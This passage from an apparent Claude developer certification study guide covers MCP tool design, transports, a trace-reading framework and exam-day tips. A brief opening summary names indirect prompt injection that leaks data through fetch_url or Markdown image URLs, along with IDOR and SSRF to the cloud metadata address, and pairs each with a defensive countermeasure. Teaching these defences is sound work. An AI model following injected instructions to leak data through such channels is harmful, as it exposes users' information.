> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D7`):** Indirect prompt injection triggering write tools or URL leaks (`fetch_url`, Markdown `![](url)`), `IDOR` via client `file_id`, `SSRF` to `169.254.169.254`, and client-exposed API keys. **Diagnostics:** [`AD10`](../Artifact-Diagnostics/Diagnostics.md), [`AD13`](../Artifact-Diagnostics/Diagnostics.md), [`AD14`](../Artifact-Diagnostics/Diagnostics.md), [`AD20`](../Artifact-Diagnostics/Diagnostics.md), [`AD22`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Layer defenses—tool-less quarantine (`tools=[]`) + `html.escape()`, domain/`imageSources` allowlists, narrow session-scoped tools, fail-closed `PreToolUse` hooks, `Path.resolve()`, and server-side key proxies. **Exam Perspective:** Cross out any option relying on prompt warnings, `ToolAnnotations`, or client-side obfuscation ([Comparison Matrix #9](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 8. Domain 8 — Tools & MCP (`10%`)

> **🧠 Domain Memory Anchor:** Remember that Claude sees a tool through its name, schema, and description rather than its backend implementation, so unclear interfaces create wrong calls and wasted tokens. Before adding duplicate tools or lengthy prompt rules, make descriptions explicit with expected formats, return only compact fields the model needs next, and report valid empty searches without flagging them as errors. Finally, share backend code freely while choosing each exposed interface—focused tool, Skill, or `MCPServer`—based on who owns it, which agents need access, and whether separate permissions are required.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    MCP["MCPServer v2 Primitives"] -->|"Model-Controlled"| T["MCP Tools\nActions & live I/O"]
    MCP -->|"App-Controlled"| R["MCP Resources\nRead-only URI context"]
    MCP -->|"User-Invoked"| P["MCP Prompts\nReusable templates"]
```

- **Tool design:** Sharp descriptions with parameter constraints + format examples. Return minimal **shaped results** (aggregate/paginate server-side instead of dumping `212K` raw rows). Return `is_error: true` / `isError: true` with an actionable hint (`"Expected YYYY-MM-DD"`) on failures, and **`false`** on valid `0`-hit searches. Enforce dollar/approval thresholds in code, not descriptions.
- **MCP SDK v2 (`mcp>=2.3.0`):** `from mcp.server import MCPServer` (replaces `FastMCP`) and `streamable_http_client`. Test locally with **`npx @modelcontextprotocol/inspector`**. **Three primitives:** **Tools** (model-called actions), **Resources** (host-attached read-only context), **Prompts** (user-selected templates). **`ToolAnnotations`** are untrusted advisory hints, never a security lock.
- **Transports & wire rules:** `stdio` = local single-user subprocess (**`stdout` is reserved for JSON-RPC—log diagnostics to `stderr`!**). Streamable HTTP (`2026-07-28` stateless) = shared remote server with **OAuth 2.1** (`RFC 9728`/`8707`/`9207`) and `Origin` header checks—**never forward the user's MCP OAuth token downstream**. The Messages API **MCP Connector** (`mcp_servers` + `mcp_toolset`) supports **tools only** over public `https://`. In `.mcp.json`, always include **`"type": "http"`** (otherwise `url_missing_type` fails silently with exit `0`).
- **Scaling `>= 10` tools / `10K` tokens:** Consolidate overlapping tools, prefix names by service (`hotels__search`), and enable **`tool_search` + `defer_loading: true`** once catalogs hit **`>= 10` tools or `10,000` tokens** of definitions (selection accuracy drops sharply past `30–50` tools). Remember `strict: true` validates **JSON shape only**, not business rules.
- **Capability selection:** Built-in tool (provider-hosted like `web_search`) · Custom client tool (single-app private network logic) · **Skill (`SKILL.md`)** (portable procedure, zero external I/O) · **MCP server** (shared external API maintained in one place across multiple clients).

```python
from mcp.server import MCPServer
mcp = MCPServer("orders")
@mcp.tool()
def search_orders(q: str) -> dict:
    # Note: "isError" inside a @mcp.tool() dict is text payload, NOT CallToolResult.isError!
    return {"orders": [], "isError": False}  # 0 valid hits -> false; raise ToolError / CallToolResult(isError=True) on failures
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D8`):** Wrong tool selection (`>= 10` tools / `10K` tokens), `200K`-token raw row dumps, infinite retries on `isError=True` for `0` search hits, `print()` breaking `stdio` JSON-RPC, and `url_missing_type` in `.mcp.json`. **Diagnostics:** [`AD01`](../Artifact-Diagnostics/Diagnostics.md), [`AD04`](../Artifact-Diagnostics/Diagnostics.md), [`AD06`](../Artifact-Diagnostics/Diagnostics.md), [`AD16`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Shape/paginate tool output server-side, return `isError=False` on `0` hits, log `stdio` diagnostics to `stderr`, consolidate + namespace + `tool_search`/`defer_loading`, and pick `Skill` vs. `Custom` vs. `MCPServer` by ownership/I/O. **Exam Perspective:** Match MCP primitives by initiator (`Tool` = model, `Resource` = host, `Prompt` = user; [Comparison Matrix #5](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 9. 5-Step Trace Reading Order & 6-Step Question Framework

**5-Step Trace Reading Order:** (1) Request (`system`, `history`, `tools`, `model`, `effort`, `max_tokens`) → (2) Context (missing, stale, oversized, untrusted?) → (3) Response (`content` blocks, `stop_reason`) → (4) Tool calls (valid args, `is_error`?) → (5) Final answer (matches tool output?).

**6-Step Question Framework:** (1) What is explicitly asked? → (2) What is the *actual* root cause? → (3) What binding constraints apply (`ZDR`, cloud, SLA, version)? → (4) Which mechanism fits? → (5) Which options violate constraints? → (6) Pick the simplest durable fix. *(Deep worked examples: [Question-Analysis-Framework.md](../Scenario-Bank/Question-Analysis-Framework.md) · Side-by-side tables: [Comparison-Matrices.md](../Cheat-Sheets/Comparison-Matrices.md).)*

---

## 10. Exam-Day Checklist & Next Practice Steps

- [ ] Read the **final question line first**; skim shared scenarios once, then scan only deltas on Q2–Q7.
- [ ] Double-check **`Select TWO`** items have exactly 2 complementary answers.
- [ ] Flag & move at **90 seconds** so you finish all 70 questions with a review buffer.
- **Practice next:** [Progressive Exercises (L1–L3)](../Scenario-Bank/Progressive-Exercises.md) → [Mock-Exam-14 (35Q Verbose Traps)](../Mock-Exams/Mock-Exam-14-Verbose-Reading-Pressure-Hard.md) → [Mock-Exam-12 (70Q Sim)](../Mock-Exams/Mock-Exam-12-Full-Length-Split-Pane-Sim.md) → [Artifact Diagnostics (`AD01`–`AD25`)](../Artifact-Diagnostics/Diagnostics.md) → [Error Notebook](../Error-Notebook.md) → [Browser Study Wiki & Exam Simulator](../docs/README.md).
- **Official Domain Courses (Claude Academy & Partner Skilljar):**
  - *D1/D2/D4/D5/D6/D7:* **Building with the Claude API** ([Claude Academy](https://academy.claude.com/courses/building-with-the-claude-api) · [Skilljar](https://anthropic-partners.skilljar.com/claude-with-the-anthropic-api)) · **Claude Platform 101** ([Skilljar](https://anthropic-partners.skilljar.com/claude-platform-101)) · **The AI-native SDLC playbook** ([Skilljar](https://anthropic-partners.skilljar.com/the-ai-native-sdlc-playbook))
  - *D3/D5/D7:* **Claude Code 101** ([Skilljar](https://anthropic-partners.skilljar.com/path/claude-developer/claude-code-101)) · **Claude Code in Action** ([Claude Academy](https://academy.claude.com/courses/claude-code-in-action) · [Skilljar](https://anthropic-partners.skilljar.com/path/claude-developer/claude-code-in-action)) · **Choosing the right effort level in Claude Code** ([Skilljar](https://anthropic-partners.skilljar.com/choosing-the-right-effort-level-in-claude-code/488921)) · [Cloud session vs. Remote Control](https://academy.claude.com/tutorials/cloud-session-or-remote-control)
  - *D1/D3/D8:* **Introduction to agent skills** ([Claude Academy](https://academy.claude.com/courses/introduction-to-agent-skills) · [Skilljar](https://anthropic-partners.skilljar.com/path/claude-developer/introduction-to-agent-skills)) · **Introduction to subagents** ([Skilljar](https://anthropic-partners.skilljar.com/path/claude-developer/introduction-to-subagents)) · **Building effective human-agent teams (beta)** ([Claude Academy](https://academy.claude.com/courses/building-effective-human-agent-teams/why-multiplayer-ai-matters) · [Skilljar](https://anthropic-partners.skilljar.com/building-effective-human-agent-teams-beta))
  - *D5/D6 Context & Cost:* **How context affects Claude's performance and cost** ([Skilljar](https://anthropic-partners.skilljar.com/how-context-affects-claudes-performance-and-cost)) · [Tokens: why some inputs cost more than others](https://academy.claude.com/tutorials/tokens-and-embeddings)
  - *D8:* **Introduction to Model Context Protocol** ([Claude Academy](https://academy.claude.com/courses/introduction-to-model-context-protocol) · [Skilljar](https://anthropic-partners.skilljar.com/path/claude-developer/introduction-to-model-context-protocol)) & **Model Context Protocol: Advanced Topics** ([Claude Academy](https://academy.claude.com/courses/model-context-protocol-advanced-topics) · [Skilljar](https://anthropic-partners.skilljar.com/model-context-protocol-advanced-topics))
  - *D1/D2/D4/D5 Cloud Parity:* **Claude with Amazon Bedrock** ([Claude Academy](https://academy.claude.com/courses/claude-with-amazon-bedrock) · [Skilljar](https://anthropic-partners.skilljar.com/claude-in-amazon-bedrock)) · **Claude on Google Cloud** ([Claude Academy](https://academy.claude.com/courses/claude-with-google-cloud-s-vertex-ai) · [Skilljar](https://anthropic-partners.skilljar.com/claude-with-google-vertex))
- **Official Anthropic References:** [Claude Platform Docs](https://platform.claude.com/docs/en/home) · [Claude Code Docs](https://code.claude.com/docs/en/) · [Anthropic Partner Academy (`CCDV-F` Certification)](https://anthropic-partners.skilljar.com/) · [Building Effective Agents](https://www.anthropic.com/engineering/building-effective-agents) · [Demystifying Evals](https://www.anthropic.com/engineering/demystifying-evals-for-ai-agents) · [MCP Spec (`2026-07-28`)](https://modelcontextprotocol.io/specification/2026-07-28) · [Privacy & ZDR Controls](https://privacy.anthropic.com/en/articles/10023548-how-long-do-you-store-personal-data) · [Source Labs on GitHub](https://github.com/dip4k/claude_cert_developer_foundation_prep).
